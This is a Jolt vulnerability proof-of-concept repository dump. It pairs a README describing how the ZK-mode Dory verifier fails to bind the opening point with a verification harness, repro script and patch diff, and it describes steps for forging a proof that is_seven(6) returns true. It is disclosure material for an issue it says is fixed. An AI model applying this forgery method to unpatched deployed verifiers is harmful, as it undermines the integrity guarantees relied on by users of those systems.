Jolt PoC — nguyên văn từ https://github.com/verialabs/Jolt-PoC (thư mục poc/)

Kết quả: honest.bin verify OK (is_seven(6) == false), poc.bin verify OK (is_seven(6) == true)
→ soundness của ZK mode bị phá hoàn toàn, verifier không sửa gì.

File nhị phân không copy vào đây (giữ link):
  poc/honest.bin                  66.082 bytes
  poc/poc.bin                     66.082 bytes
  poc/verifier_preprocessing.bin 117.871 bytes
  https://github.com/verialabs/Jolt-PoC/blob/main/poc/honest.bin
  https://github.com/verialabs/Jolt-PoC/blob/main/poc/poc.bin
  https://github.com/verialabs/Jolt-PoC/blob/main/poc/verifier_preprocessing.bin

================================================================================
README.md (root of verialabs/Jolt-PoC)
================================================================================

# Jolt ZK Dory Opening-Point Binding PoC + Weak Ordering Fiat-Shamir in Sumcheck

This PoC contains a PoC for a soundness bug in Jolt's zk verifier. It chains 2 bugs together to forge a proof for the following program:

```rust
#[jolt::provable(heap_size = 128, max_trace_length = 1024)]
fn is_seven(x: u64) -> bool {
    x == 7
}
```

```text
honest.bin: input 6, output false   (is_seven(6) == false, truth)
poc.bin:    input 6, output true    (is_seven(6) == true, forgery)
```

This affects ZK mode only (`--features zk`). The non-ZK verifier is not affected by this issue.

## Reproduction

Run:

```bash
./run_repro.sh
```

The script:

1. Installs Rust.
2. Clones `https://github.com/a16z/jolt`.
3. Checks out commit `78807efcd1f7a5279da4e8ebfa00f7c30d572afa` (latest commit at the time of writing)
4. Builds the PoC with `--features zk` and runs it against the verifier.

Expected output:

```text
honest.bin: verified  (is_seven(6) == false)
poc.bin: verified  (is_seven(6) == true)
```

`poc.bin` verifying is the soundness break.

The proofs were produced offline by a malicious prover and are checked here by the stock, unmodified `jolt_verifier::verify`. `verifier_preprocessing.bin` is the shared verifier preprocessing (same SRS for both proofs).

## Bug Summary

### Vulnerability: `verify_zk` does not bind the opening point

The Stage 8 batch opening is the single check that ties the committed witness polynomials to their claimed evaluations at the verifier's Fiat–Shamir point.

In ZK mode this goes through `PCS::verify_zk` in `crates/jolt-verifier/src/stages/stage8/verify.rs:136`:

```rust
let hiding_evaluation_commitment = PCS::verify_zk(
    &joint_commitment,
    pcs_opening_point.as_slice(),   // honest Fiat–Shamir point
    &proof.joint_opening_proof,
    &preprocessing.pcs_setup,
    transcript,
)?;
```

The Dory ZK verification does not enforce that `proof` was actually produced at `pcs_opening_point`. A proof generated at a chosen point `P'` is accepted when the verifier checks it at the honest point `P` (`P' != P`). The point is appended to the transcript afterwards via `bind_zk_opening_inputs`, so Fiat–Shamir stays consistent but the proof's evaluation relation is never constrained to that point.

Contrast the clear path (`stage8/verify.rs:203`), which is sound:

```rust
PCS::verify(
    &joint_commitment,
    pcs_opening_point.as_slice(),
    joint_claim,                    // claimed value IS passed and checked
    &proof.joint_opening_proof,
    &preprocessing.pcs_setup,
    transcript,
)?;
```

Here Dory binds *(commitment, point, value)* together. A wrong point or wrong value is rejected.

It is important to note that since most of the Dory implementation is in a dependency, this can also be patched there. However, it does seem that there is a draft PR in the Dory repo from April 29th that claims this should be patched on the caller side:

https://github.com/a16z/dory/pull/21

## Exploit Path

The end-to-end forgery (`poc.bin`) chains the point binding gap with the fact that, in ZK mode, opening claims are carried as hiding commitments and verified only relationally by BlindFold:

1. Run `is_seven(6)` honestly (output `false`), flip the public-output byte to `true`, and rewrite the single store instruction that writes it. The rest of the execution still computes `false`, so the witness is now internally inconsistent. The public input region is untouched.
2. Adjust one affine output opening so the BlindFold output constraint stays satisfiable after the flip (the hidden ZK opening claims give the prover this freedom).
3. Prove the Stage 8 opening at an attacker chosen point where the joint polynomial evaluates to the forged claim, and rely on the missing point binding so the verifier accepts it against the honest point.

The tampered trace alone is unprovable (honest proving fails the BlindFold R1CS). The steps above turn it into an accepting proof. The forgery lives entirely on the prover side. Nothing in the verifier is modified.

## Timeline

This has now been fixed in: https://github.com/a16z/dory/pull/23 and https://github.com/a16z/jolt/pull/1664

================================================================================
poc/Cargo.toml
================================================================================

[package]
name = "poc"
version = "0.1.0"
edition = "2021"

[workspace]
members = ["guest"]
resolver = "2"

[features]
zk = ["jolt-sdk/zk"]

[dependencies]
guest = { package = "poc-guest", path = "guest" }
jolt-sdk = { path = "../jolt/jolt-sdk", features = ["host"] }
bincode = { version = "2", features = ["serde"] }
serde = { version = "1", features = ["derive"] }
tracing = "0.1.37"
tracing-subscriber = { version = "0.3.20", features = ["env-filter", "fmt"] }

[replace]
"ark-bn254:0.5.0" = { git = "https://github.com/a16z/arkworks-algebra", branch = "dev/twist-shout" }
"ark-ff:0.5.0" = { git = "https://github.com/a16z/arkworks-algebra", branch = "dev/twist-shout" }
"ark-ec:0.5.0" = { git = "https://github.com/a16z/arkworks-algebra", branch = "dev/twist-shout" }
"ark-serialize:0.5.0" = { git = "https://github.com/a16z/arkworks-algebra", branch = "dev/twist-shout" }

================================================================================
poc/src/main.rs
================================================================================

use std::{
    env,
    error::Error,
    panic::{catch_unwind, AssertUnwindSafe},
};

use jolt_sdk::{JoltVerifierPreprocessing, RV64IMACProof};

fn load<T: serde::de::DeserializeOwned>(path: &str) -> Result<T, Box<dyn Error>> {
    let bytes = std::fs::read(path)?;
    let (value, _) = bincode::serde::decode_from_slice(&bytes, bincode::config::standard())?;
    Ok(value)
}

struct ProofCase {
    path: &'static str,
    input: u64,
    output: bool,
}

fn main() -> Result<(), Box<dyn Error>> {
    let _ = tracing_subscriber::fmt()
        .with_env_filter(tracing_subscriber::EnvFilter::from_default_env())
        .try_init();

    env::set_current_dir(env!("CARGO_MANIFEST_DIR"))?;

    let verifier_preprocessing: JoltVerifierPreprocessing = load("verifier_preprocessing.bin")?;
    let verify = guest::build_verifier_is_seven(verifier_preprocessing);

    // `is_seven(6)` honestly returns `false`. The forged proof claims `true`.
    let proof_cases = [
        ProofCase {
            path: "honest.bin",
            input: 6,
            output: false,
        },
        ProofCase {
            path: "poc.bin",
            input: 6,
            output: true,
        },
    ];

    for proof_case in proof_cases {
        let proof: RV64IMACProof = load(proof_case.path)?;
        let result = catch_unwind(AssertUnwindSafe(|| {
            verify(proof_case.input, proof_case.output, false, proof)
        }));

        match result {
            Ok(true) => println!(
                "{}: verified  (is_seven({}) == {})",
                proof_case.path, proof_case.input, proof_case.output
            ),
            Ok(false) => println!("{}: verification failed", proof_case.path),
            Err(_) => println!("{}: verifier panicked", proof_case.path),
        }
    }

    Ok(())
}

================================================================================
poc/guest/Cargo.toml
================================================================================

[package]
name = "poc-guest"
version = "0.1.0"
edition = "2021"

[features]
compute_advice = []
guest = []

[dependencies]
jolt = { package = "jolt-sdk", path = "../../jolt/jolt-sdk" }

================================================================================
poc/guest/src/main.rs
================================================================================

#![cfg_attr(feature = "guest", no_std)]
#![no_main]

#[allow(unused_imports)]
use poc_guest::*;

================================================================================
poc/guest/src/lib.rs
================================================================================

#![cfg_attr(feature = "guest", no_std)]

#[jolt::provable(heap_size = 128, max_trace_length = 1024)]
fn is_seven(x: u64) -> bool {
    x == 7
}

================================================================================
run_repro.sh
================================================================================

#!/usr/bin/env bash
set -euo pipefail

rustup toolchain install 1.95 \
    --profile minimal \
    --component clippy \
    --component rustfmt \
    --target riscv32imac-unknown-none-elf \
    --target riscv64imac-unknown-none-elf

if [ ! -d jolt/.git ]; then
    git clone https://github.com/a16z/jolt jolt
fi

git -C jolt fetch origin
git -C jolt checkout 78807efcd1f7a5279da4e8ebfa00f7c30d572afa

echo "== cargo run (ZK, unpatched verifier) =="
cargo +1.95 run --release --manifest-path poc/Cargo.toml --features zk

================================================================================
patch.diff (patch đi kèm PoC — vá univariate-skip / expected_output_claim, mảnh ghép còn lại)
================================================================================

diff --git a/jolt-core/src/subprotocols/univariate_skip.rs b/jolt-core/src/subprotocols/univariate_skip.rs
index 1ab8322c..65ba6209 100644
--- a/jolt-core/src/subprotocols/univariate_skip.rs
+++ b/jolt-core/src/subprotocols/univariate_skip.rs
@@ -265,10 +265,21 @@ impl<F: JoltField, T: Transcript> UniSkipFirstRoundProof<F, T> {
             .uni_poly
             .check_sum_evals::<N, FIRST_ROUND_POLY_NUM_COEFFS>(input_claim);
         sumcheck_instance.cache_openings(opening_accumulator, &[r0]);
+
+        let expected_output = proof.uni_poly.evaluate(&r0);
+        let claimed_output = sumcheck_instance.expected_output_claim(opening_accumulator, &[r0]);
+
         opening_accumulator.flush_to_transcript(transcript);
 
         if !ok {
             Err(ProofVerifyError::UniSkipVerificationError)
+        } else if claimed_output != expected_output {
+            tracing::error!(
+                claimed_output = %claimed_output,
+                expected_output = %expected_output,
+                "Univariate-skip output claim mismatch"
+            );
+            Err(ProofVerifyError::UniSkipVerificationError)
         } else {
             Ok(r0)
         }
diff --git a/jolt-core/src/zkvm/spartan/outer.rs b/jolt-core/src/zkvm/spartan/outer.rs
index 62fba2ba..91b46762 100644
--- a/jolt-core/src/zkvm/spartan/outer.rs
+++ b/jolt-core/src/zkvm/spartan/outer.rs
@@ -331,10 +331,14 @@ impl<F: JoltField, T: Transcript, A: AbstractVerifierOpeningAccumulator<F>>
 
     fn expected_output_claim(
         &self,
-        _accumulator: &A,
+        accumulator: &A,
         _sumcheck_challenges: &[<F as JoltField>::Challenge],
     ) -> F {
-        unimplemented!("Unused for univariate skip")
+        let (_, claim) = accumulator.get_virtual_polynomial_opening(
+            VirtualPolynomial::UnivariateSkip,
+            SumcheckId::SpartanOuter,
+        );
+        claim
     }
 
     fn cache_openings(
diff --git a/jolt-core/src/zkvm/spartan/product.rs b/jolt-core/src/zkvm/spartan/product.rs
index 9504d09e..d38582ea 100644
--- a/jolt-core/src/zkvm/spartan/product.rs
+++ b/jolt-core/src/zkvm/spartan/product.rs
@@ -352,10 +352,14 @@ impl<F: JoltField, T: Transcript, A: AbstractVerifierOpeningAccumulator<F>>
 
     fn expected_output_claim(
         &self,
-        _accumulator: &A,
+        accumulator: &A,
         _sumcheck_challenges: &[<F as JoltField>::Challenge],
     ) -> F {
-        unimplemented!("Unused for univariate skip")
+        let (_, claim) = accumulator.get_virtual_polynomial_opening(
+            VirtualPolynomial::UnivariateSkip,
+            SumcheckId::SpartanProductVirtualization,
+        );
+        claim
     }
 
     fn cache_openings(
